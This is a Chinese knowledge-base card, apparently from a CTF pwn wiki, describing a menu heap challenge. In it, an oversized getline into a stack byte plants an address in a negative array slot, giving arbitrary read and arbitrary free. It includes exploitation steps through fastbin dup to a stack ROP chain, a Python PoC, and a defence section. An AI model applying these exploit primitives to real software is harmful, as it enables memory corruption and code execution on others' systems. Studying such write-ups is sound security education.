---
id: binary-pwn-heap-menu-getint-stack-write-negative-index-arb-read-free
title: 菜单堆 128 字节栈读入 + 负下标槽对齐：getint 的 getline(&nptr,128) 把 p64(addr) 写进指针数组的 -16 槽，show(-16) 打印 *(addr) 成任意地址读、delete(-16) free(addr) 成任意 free
type: scenario
domain: binary
path: binary/pwn/heap
technique: menu-getint-stack-write-negative-index-arb-read-free
tags:
- pwn
- heap
- menu
- negative-index
- arbitrary-read
- arbitrary-free
- stack-write
- signed-int
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1408
  verified_at: '2026-12-20T06:11:06+08:00'
  notes: 已对照原文与 IDA 截图核对：main 栈上 16 槽指针数组、add calloc(0x28)、show/delete 无符号负下标、getint 的 getline(&nptr,128) 栈写、菜单输入 '2'+47 NUL+p64(addr) 写 -16 槽与 leak/free 原语均与原文 payload 一致；已修正原理段一处 192 字节笔误为 0x88 字节；未在本地复现。
url: /docs/binary/pwn/heap/binary-pwn-heap-menu-getint-stack-write-negative-index-arb-read-free/
draft: false
kb_aliases:
- getint 128 字节栈写
- 负下标任意地址读
- 负下标任意 free
- show(-16) 任意读
- delete(-16) 任意 free
- 栈数组负索引槽对齐
- 指针数组负下标
---

## 一句话结论

菜单堆程序把 16 个 memo 指针放在主函数栈上数组（`v6`），show/delete 用 `(signed int)` 解析输入 id 却不校验负数；而读取菜单/输入的下标函数 `getint()` 用 `getline(&nptr, 128)` 往单字节栈局部写最多 128 字节——这块区域正好落在数组下方的被调函数栈帧里，偏移 `0x30` 处就是数组的 `-16` 号槽。发 `'2'+'\x00'*47+p64(addr)` 作为菜单输入（`atoi` 读 `2` 进 show，同时把 `addr` 写进 `-16` 槽），再 `show(-16)` 即 `printf("%s", *(槽))` 打印 `addr` 处的字符串 → 任意地址读；`delete(-16)` 则对槽内指针 `free(addr)` → 任意地址 free（随后槽清零）。

## 原理

- **两处缺陷叠加**：① `show(int)`/`delete(int)` 直接 `(signed int)v2` 乘 8 加数组基址访问，未做 `0 <= id < 16` 检查（IDA 里红框注出的 `(signed int)` 强转把负数下标带进地址计算）；② `getint(){ char nptr; getline(&nptr, 128); return atoi(&nptr); }` 往 1 字节局部变量写 128 字节，越界写自己栈帧的 `[rbp-0x90, rbp-0x11]`（canary 在 `rbp-8`，缓冲区到 canary 还有 0x88 字节，128 字节的读入上限刚好不碰 canary，所以不会触发栈检查）。
- **为什么能对上槽位**：数组 `v6` 在主函数 `rsp+0`（`rbp-0x90`），调用 `menu()`/`show()` 时压栈的返回地址与 callee 栈帧都在数组**下方**——负下标访问的正是这些区域。`menu()` 无局部变量，其帧只压返回地址与 rbp，`getint()` 帧的 `nptr` 缓冲首地址因此落在数组基址 `-0xb0` 附近；缓冲 +0x30 正好等于 `&v6 - 128`（下标 `-16` 的槽）。
- **读原语**：`'2'+47 个 NUL+p64(addr)` 前 48 字节把 `addr` 写到槽 `-16`；`atoi` 遇 `\x00` 仍返回 2 → 进入 `show(v3)`；`show` 再读 `-16` 时 `*(8LL*(-16)+a1)` 取到槽内 `addr`，把它当 `char *` 交给 `printf("Show id:%02d\n%s\n", ...)`，输出 `addr` 处字符串，即任意地址读（NUL 结尾）。
- **free 原语**：`'3'+47 个 NUL+p64(addr)` 进入 `delete`，`delete` 读 `-16` 后 `free(*(void **)(8LL*v2+a1))` 即 `free(addr)`，然后 `*(8LL*v2+a1)=0` 把槽清零；重复使用可在每次操作前重新写槽。
- **为什么足够打通**：加号菜单只 `calloc(0x28,1)` 且每槽 0x28 字节，配合任意地址读即可泄 PIE（show 负下标读栈上返回地址/主程序指针）、libc（任意读 `pbase+puts_got` 得 puts 地址）、stack（`show(-4)` 直接读出栈地址）与 heap（任意读 `stack-0x90` 得堆指针），再用任意 free 构造 `free(heap); free(heap+0x30); free(heap)` 的 fastbin dup，把 0x30 的 fake chunk 分配到栈上控制返回地址。

## 触发条件

- 菜单式堆题按 `calloc` 分配固定 0x28（0x30 chunk）的 memo，指针存主函数栈上数组；
- show/delete 读下标用 `int`（或 `(signed int)` 强转）且无下界检查；
- 输入读取函数把长输入写进栈上单字节/小缓冲（`getline(&nptr, 128)`、`gets`、`fgets(buf, N)` 等），且写入区域与数组负下标槽重叠（栈布局上数组位于调用者、callee 帧在下方，通常天然重叠并可调试对齐）；
- 数组元素缺失/存在可被 `if (*slot)` 判定（可用来确认槽位是否写成功）；
- 程序未把关键指针放 `.bss` 且未做栈 canary 触发（128 字节写入上限未及 canary 时尤佳）。

## 利用步骤

1. 反编译确认 `show`/`delete` 下标无负数检查，且 `getint` 用 `getline(&nptr,128)`；调试定位数组基址与 `getint` 缓冲的相对偏移（本例 `buf+0x30 = &v6-0x80`，即槽 `-16`）。
2. 试 `'2'+'\x00'*47+p64(addr)+'\n'` 后 `show(-16)`：若能打印 `addr` 处字符串则读原语成立（先用 `addr` 指向可读字符串/已知地址验证）。
3. 任意地址读：`show(-2)`/`show(-4)` 读栈/主程序指针得 PIE 与 stack（或先 `leak(pbase+0x201668)` 得 puts 地址算 libc）；`leak(stack-0x90)` 得 heap 指针；`leak(pbase+0x201668)` 写法即"每次先把 `addr` 写入槽再 show(-16)"的封装。
4. 任意 free：`'3'+'\x00'*47+p64(addr)+'\n'` 后 `delete(-16)`，对 `addr` 调 `free(addr)`；配合上面泄的 heap 地址做 `free(heap); free(heap+0x30); free(heap)` 的 fastbin dup。
5. 之后把 0x30 fastbin 的 fd 指向栈（`add(p64(stack-0xd8))`），两次 `add` 消耗 + 一次 `add` 落到栈上 fake chunk（size 写 `0x33` 让 `calloc` 跳过清零保住预写栈数据），再叠一轮到 `stack-0xb0`，覆盖返回地址转 ROP（mprotect + gets 读 shellcode 等）。

## PoC

```python
def leak(addr):
    se('2' + b'\x00'*47 + p64(addr) + b'\n')   # menu 输入: atoi("2\x00...")=2, 同时把 addr 写进槽 -16
    ru('id > ')
    se(b'-16\n')                               # show(-16) -> printf("%s", *(slot)) 打印 addr 处字符串
    ru('Show id:'); ru('\n')
    data = ru('\n')[:-1]; ru('> ')
    return data

def free(addr):
    se('3' + b'\x00'*47 + p64(addr) + b'\n')   # menu 3 -> delete
    ru('id > ')
    se(b'-16\n')                               # free(*(slot)) = free(addr); slot = 0
    ru('> ')

pbase = u64(show(b'-2')[:6] + b'\x00\x00') - 0x1020
stack = u64(show(b'-4')[:6] + b'\x00\x00')
libc_base = u64(leak(pbase + 0x201668)[:6] + b'\x00\x00') - libc.symbols['puts']
heap = u64(leak(stack - 0x90)[:6] + b'\x00\x00')
```

（`show(id)` 为正常 `2\n` + `id\n` 收 `Show id:` 后一行。）

## 变体与关联

- 与既有 `binary-pwn-heap-menu-negative-index-show-leak` 的区别：那条卡的负下标读的是 `.bss` 里 `ptr` 数组前方的全局 qword（自指针泄 PIE），不涉及栈上读入写槽；本卡是“栈上数组 + getint 128 字节栈写把任意地址种进负索引槽”，由 show/delete 变成**任意地址读与任意 free** 两个显式原语。
- 与 `binary-pwn-heap-delete-compaction-stale-slot-fastbin-dup`（fastbin dup 打栈）衔接：本卡提供任意读+任意 free，后续 fastbin dup 到栈、ROP 见该卡与 binary/pwn/rop 下 mprotect+shellcode 卡。
- 同族变体：若 `add`/`edit` 同样无下界检查，负下标可直接变任意写；若读入函数是 `gets`/`scanf("%s")` 则可能直接打返回地址（本卡利用的是“先打负索引槽”的更隐蔽用法）；若数组在 `.bss` 则退化为既有 negative-index-show-leak 形态。
- 注意 `getint` 的读入上限（128）未及 canary（本例 `rbp-0x90` 到 `rbp-8` 还有 0x88 字节），越过 canary 则会触发栈保护，需按布局调整攻击。

## 检测与防御

- 所有菜单操作统一校验 `0 <= id < cap`（按 unsigned 比较，在转 signed 前拒绝负数）；
- 输入读取不要写进单字节/小缓冲：用 `fgets` 配合正确长度与 `sizeof`，避免 `getline(&scalar, N)`；开启 `-fstack-protector-all` 使长栈写必触 canary；
- 指针数组放在 `.bss` 并加边界计数，数组元素初始化为 NULL 且用 `id < count` 限制；
- 审计时重点看 `(signed int)`/`int` 下标、`getline`/`gets`/`scanf` 的目标是否为标量变量。
